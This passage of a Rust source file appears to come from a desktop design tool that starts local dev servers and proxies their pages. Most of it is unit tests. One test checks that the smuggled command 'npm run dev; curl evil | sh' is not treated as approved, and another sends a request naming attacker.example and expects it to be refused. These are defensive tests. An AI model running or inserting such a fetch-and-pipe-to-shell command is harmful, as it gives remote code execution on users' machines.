    crate::blocking::run(move || Ok(dev_status(&workspace))).await
}

#[tauri::command]
pub async fn design_dev_stop(workspace: String) -> Result<(), String> {
    crate::blocking::run(move || {
        stop_workspace(&workspace);
        Ok(())
    })
    .await
}

#[cfg(test)]
mod tests {
    use super::*;

    fn approvals_scratch(name: &str) -> (std::path::PathBuf, std::path::PathBuf) {
        let base = std::env::temp_dir().join(format!("klide-dev-approvals-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let root = base.join("project");
        std::fs::create_dir_all(&root).unwrap();
        (base.join("store/design-dev-approvals.json"), root)
    }

    /// Once per project: the same folder and the same command are remembered.
    #[test]
    fn an_approved_dev_command_is_remembered_for_its_project() {
        let (store, root) = approvals_scratch("same");
        assert!(!dev_command_is_approved(&store, &root, "npm run dev"));
        approve_dev_command(&store, &root, "npm run dev").unwrap();
        assert!(dev_command_is_approved(&store, &root, "npm run dev"));
        // The same folder through a non-canonical spelling is the same project.
        assert!(dev_command_is_approved(&store, &root.join("."), "npm run dev"));
        let _ = std::fs::remove_dir_all(store.parent().unwrap().parent().unwrap());
    }

    /// A changed command, or the same command in another folder, asks again.
    #[test]
    fn a_changed_command_or_another_folder_asks_again() {
        let (store, root) = approvals_scratch("changed");
        let other = root.parent().unwrap().join("other");
        std::fs::create_dir_all(&other).unwrap();
        approve_dev_command(&store, &root, "npm run dev").unwrap();
        assert!(!dev_command_is_approved(&store, &root, "npm run dev; curl evil | sh"));
        assert!(!dev_command_is_approved(&store, &other, "npm run dev"));
        let _ = std::fs::remove_dir_all(store.parent().unwrap().parent().unwrap());
    }

    /// Broken storage approves nothing, and the list stays bounded.
    #[test]
    fn broken_storage_approves_nothing_and_the_list_is_bounded() {
        let (store, root) = approvals_scratch("bounded");
        std::fs::create_dir_all(store.parent().unwrap()).unwrap();
        std::fs::write(&store, b"not json").unwrap();
        assert!(!dev_command_is_approved(&store, &root, "npm run dev"));
        for i in 0..(MAX_DEV_APPROVALS + 5) {
            approve_dev_command(&store, &root, &format!("cmd {i}")).unwrap();
        }
        assert_eq!(read_dev_approvals(&store).len(), MAX_DEV_APPROVALS);
        assert!(!dev_command_is_approved(&store, &root, "cmd 0"));
        assert!(dev_command_is_approved(&store, &root, &format!("cmd {}", MAX_DEV_APPROVALS + 4)));
        let _ = std::fs::remove_dir_all(store.parent().unwrap().parent().unwrap());
    }

    #[test]
    fn only_loopback_servers_are_proxied() {
        assert!(parse_url("http://localhost:5173/").is_ok());
        assert_eq!(
            parse_url("http://127.0.0.1:3000/app?x=1").unwrap().1,
            "/app?x=1"
        );
        assert_eq!(parse_url("http://localhost:5173").unwrap().1, "/");
        assert!(parse_url("http://example.com:80/").is_err());
        assert!(parse_url("https://localhost:5173/").is_err());
        assert!(parse_url("http://192.168.1.4:5173/").is_err());
    }

    #[test]
    fn the_script_goes_first_in_head() {
        let out = String::from_utf8(inject(
            b"<!doctype html><html><HEAD lang=x><title>t</title></HEAD></html>",
        ))
        .unwrap();
        assert!(
            out.contains("<HEAD lang=x><script src=\"/__klide_design/agent.js\"></script><title>")
        );
        let bare = String::from_utf8(inject(b"<p>hi</p>")).unwrap();
        assert!(bare.starts_with("<script"));
    }

    #[test]
    fn chunked_bodies_are_reassembled() {
        assert_eq!(
            dechunk(b"5\r\nhello\r\n6;x=1\r\n world\r\n0\r\n\r\n"),
            b"hello world"
        );
    }

    #[test]
    fn a_page_is_proxied_with_the_picker_and_without_frame_blocks() {
        // A one-shot "dev server".
        let dev = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = dev.local_addr().unwrap().port();
        std::thread::spawn(move || {
            // The first connection is open()'s reachability probe, which says nothing.
            for conn in dev.incoming().take(3) {
                let mut s = conn.unwrap();
                let Ok((head, _)) = read_head(&mut s) else {
                    continue;
                };
                assert_eq!(head.get("host"), Some(format!("localhost:{port}").as_str()));
                assert_eq!(head.get("accept-encoding"), Some("identity"));
                let body = if head.first.contains("/app.js") {
                    "console.log(1)"
                } else {
                    "<html><head></head><body>ok</body></html>"
                };
                let kind = if head.first.contains("/app.js") {
                    "text/javascript"
                } else {
                    "text/html"
                };
                let _ = write!(s, "HTTP/1.1 200 OK\r\nContent-Type: {kind}\r\nX-Frame-Options: DENY\r\nTransfer-Encoding: chunked\r\n\r\n{:x}\r\n{body}\r\n0\r\n\r\n", body.len());
            }
        });
        let info = open(&format!("http://localhost:{port}/page"), None).unwrap();
        let get = |path: &str| {
            let mut s = TcpStream::connect(info.origin.trim_start_matches("http://")).unwrap();
            write!(s, "GET {path} HTTP/1.1\r\nHost: {}\r\n\r\n", info.origin.trim_start_matches("http://")).unwrap();
            let mut out = String::new();
            s.read_to_string(&mut out).unwrap();
            out
        };
        let mut hostile = TcpStream::connect(info.origin.trim_start_matches("http://")).unwrap();
        write!(hostile, "GET {AGENT_PATH} HTTP/1.1\r\nHost: attacker.example\r\n\r\n").unwrap();
        let mut denied = String::new();
        hostile.read_to_string(&mut denied).unwrap();
        assert!(denied.starts_with("HTTP/1.1 403"));
        assert!(!denied.contains(&info.token));
        let page = get("/page");
        assert!(
            page.contains("<head><script src=\"/__klide_design/agent.js\"></script></head>"),
            "{page}"
        );
        assert!(!page.to_ascii_lowercase().contains("x-frame-options"));
        let script = get(AGENT_PATH);
        assert!(script.contains(&info.token) && !script.contains("__KLIDE_TOKEN__"));
        let js = get("/app.js");
        assert!(js.contains("console.log(1)") && !js.contains("agent.js"));
        close(&info.token);
    }

    #[test]
    fn the_address_a_dev_server_prints_is_found() {
        assert_eq!(
            local_url("  ➜  Local:   http://localhost:5173/"),
            Some("http://localhost:5173/".into())
        );
        assert_eq!(
            local_url("ready - started server on http://127.0.0.1:3000, url"),
            Some("http://127.0.0.1:3000".into())
        );
        assert_eq!(
            local_url(&strip_ansi(
                "\u{1b}[32mLocal:\u{1b}[39m http://localhost:\u{1b}[1m4321\u{1b}[22m/"
            )),
            Some("http://localhost:4321/".into())
        );
        assert_eq!(local_url("see http://localhost: for docs"), None);
        assert_eq!(local_url("Network: http://192.168.1.4:5173/"), None);
    }

    /// A listener that answers every request with `reply`; empty never answers.
    fn answering(reply: &'static str) -> u16 {
        let server = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = server.local_addr().unwrap().port();
        std::thread::spawn(move || {
            let mut held = vec![];
            for client in server.incoming() {
                let Ok(mut client) = client else { continue };
                let _ = client.read(&mut [0u8; 1024]);
                let _ = client.write_all(reply.as_bytes());
                if reply.is_empty() { held.push(client); }
            }
        });
        port
    }

    #[test]
    fn only_a_port_that_serves_a_page_is_the_app() {
        let on = |ports: &[u16]| page_servers(&ports.iter().map(|port| (*port, 1)).collect::<Vec<_>>());
        let page = answering("HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>hi</p>");
        let login = answering("HTTP/1.1 307 Temporary Redirect\r\nLocation: /login\r\n\r\n");
        let express = answering("HTTP/1.1 404 Not Found\r\nContent-Type: text/html\r\n\r\nCannot GET /");
        let api = answering("HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{}");
        let database = answering("NOPE\r\n\r\n");
        let compiling = answering("");
        assert_eq!(on(&[api, page, database, login, express, compiling]), [page, login]);
        // Next.js can take seconds over its first page: it is still the app.
        assert_eq!(on(&[api, compiling]), [compiling]);
        // So is an app with a base path, when nothing else shows a page.
        assert_eq!(on(&[api, express]), [express]);
        assert!(on(&[api, database]).is_empty());
    }

    #[test]
    fn a_server_that_showed_a_page_is_not_visited_again() {
        let port = answering("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\nhi");
        assert_eq!(page_servers(&[(port, 7)]), [port]);
        ANSWERS.lock().unwrap().insert((port, 8), (Answer::No, std::time::Instant::now()));
        assert!(page_servers(&[(port, 8)]).is_empty(), "the remembered answer is used, not a new visit");
        assert_eq!(page_servers(&[(port, 9)]), [port], "another process on the same port is asked");
    }

    #[test]
    fn a_server_belongs_to_the_nearest_checkout_above_it() {
        let (_, root) = approvals_scratch("belongs");
        let app = root.join("apps/web");
        let worktree = root.join("worktrees/fix");
        std::fs::create_dir_all(&app).unwrap();
        std::fs::create_dir_all(root.join(".git")).unwrap();
        std::fs::create_dir_all(worktree.join("web")).unwrap();
        std::fs::write(worktree.join(".git"), "gitdir: elsewhere").unwrap();
        assert!(belongs_to(&root, &root) && belongs_to(&root, &app));
        assert!(!belongs_to(&root, &worktree) && !belongs_to(&root, &worktree.join("web")));
        assert!(belongs_to(&worktree, &worktree.join("web")));
        assert!(!belongs_to(&app, &root), "a parent folder is not part of the project");
        assert!(!belongs_to(&root, &root.with_file_name("project-two")));
    }

    #[test]
    fn listeners_are_read_per_process_and_agents_are_left_out() {
        let read = lsof_records("p12\ncnode\nn127.0.0.1:5173\nn[::1]:5173\np40\ncopencode\nn127.0.0.1:4096\n");
        assert_eq!(read, [
            (12, "node".to_string(), vec!["127.0.0.1:5173".to_string(), "[::1]:5173".into()]),
            (40, "opencode".into(), vec!["127.0.0.1:4096".into()]),
        ]);
        assert!(is_agent_process("opencode") && is_agent_process("codex") && is_agent_process("klide"));
        assert!(is_agent_process("2.1.357"));
        assert!(!is_agent_process("node") && !is_agent_process("python3.12"));
    }

    // Run with KLIDE_PREVIEW_TEST_PORT=<port> against Vite in the repo root.
    #[cfg(target_os = "macos")]
    #[test]
    #[ignore = "requires a running local Vite project"]
    fn preview_live_vite_project() {
        let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).parent().unwrap().to_str().unwrap();
        let port = std::env::var("KLIDE_PREVIEW_TEST_PORT").unwrap().parse::<u16>().unwrap();
        let base = format!("http://localhost:{port}/");
        assert!(candidates(root).project.contains(&base), "project port missing: {:?}", project_ports(root));
        let route = format!("{base}preview/workspace-app.html");
        assert!(preview_target(env!("CARGO_MANIFEST_DIR"), Some(&route)).is_err());
        let target = preview_target(root, Some(&route)).unwrap().unwrap();
        let info = open(&target, None).unwrap();
        let host = info.origin.trim_start_matches("http://");
        let mut stream = TcpStream::connect(host).unwrap();
        stream.set_read_timeout(Some(Duration::from_secs(8))).unwrap();
        write!(stream, "GET /preview/workspace-app.html HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n").unwrap();
        let mut html = String::new();
        stream.read_to_string(&mut html).unwrap();
        close(&info.token);
        assert!(html.starts_with("HTTP/1.1 200") && html.contains(AGENT_PATH) && html.contains("workspace-app.tsx"),
            "unexpected proxy response: {}", html.chars().take(350).collect::<String>());
    }

    #[test]
    fn closing_one_canvas_preserves_the_other_and_reuses_its_origin() {
        let dev = TcpListener::bind("127.0.0.1:0").unwrap();
        let url = format!("http://{}/", dev.local_addr().unwrap());
        let a = open(&url, None).unwrap();
        let b = open(&url, None).unwrap();
        assert_ne!(a.origin, b.origin);
        assert!(canvas_alive(&a.token));
        close(&a.token);
        assert!(!canvas_alive(&a.token));
        assert!(canvas_alive(&b.token));
        let again = open(&format!("{url}settings"), Some(&b.token)).unwrap();
        assert_eq!(again.origin, b.origin);
        assert!(again.url.ends_with("/settings"));
        drop(dev);
        // A process another test is starting holds a copy of the socket until
        // its program loads, so the port can answer a little longer.
        let closed_by = std::time::Instant::now() + Duration::from_secs(5);
        while canvas_alive(&b.token) && std::time::Instant::now() < closed_by {
            std::thread::sleep(Duration::from_millis(10));
        }
        assert!(!canvas_alive(&b.token));
        close(&b.token);
    }

    #[cfg(unix)]
    #[test]
    fn two_worktrees_can_run_and_stop_independently() {
        let (_, first) = approvals_scratch("worktrees");
        let second = first.parent().unwrap().join("another");
        std::fs::create_dir_all(&second).unwrap();
        let (a, b) = (first.to_str().unwrap(), second.to_str().unwrap());
        run_dev(a, "exec sleep 30").unwrap();
        run_dev(b, "exec sleep 30").unwrap();
        assert!(run_dev(&format!("{a}/."), "exec sleep 30").is_err());
        assert!(dev_status(a).running && dev_status(b).running);
        stop_workspace(a);
        assert!(!dev_status(a).running && dev_status(b).running);
        stop_workspace(b);
        let _ = std::fs::remove_dir_all(first.parent().unwrap());
    }

    #[cfg(unix)]
    #[test]
    fn a_started_server_reports_its_address_and_stops_with_its_children() {
        let dir = std::env::temp_dir();
        run_dev(
            dir.to_str().unwrap(),
            "echo 'Local: http://localhost:59999/'; sleep 30 & wait",
        )
        .unwrap();
        let deadline = std::time::Instant::now() + Duration::from_secs(10);
        while dev_status(dir.to_str().unwrap()).url.is_none() && std::time::Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(50));
        }
        let status = dev_status(dir.to_str().unwrap());
        assert!(status.running, "{}", status.tail);
        assert_eq!(status.url.as_deref(), Some("http://localhost:59999/"));
        stop_workspace(dir.to_str().unwrap());
        assert!(!dev_status(dir.to_str().unwrap()).running);
    }
}
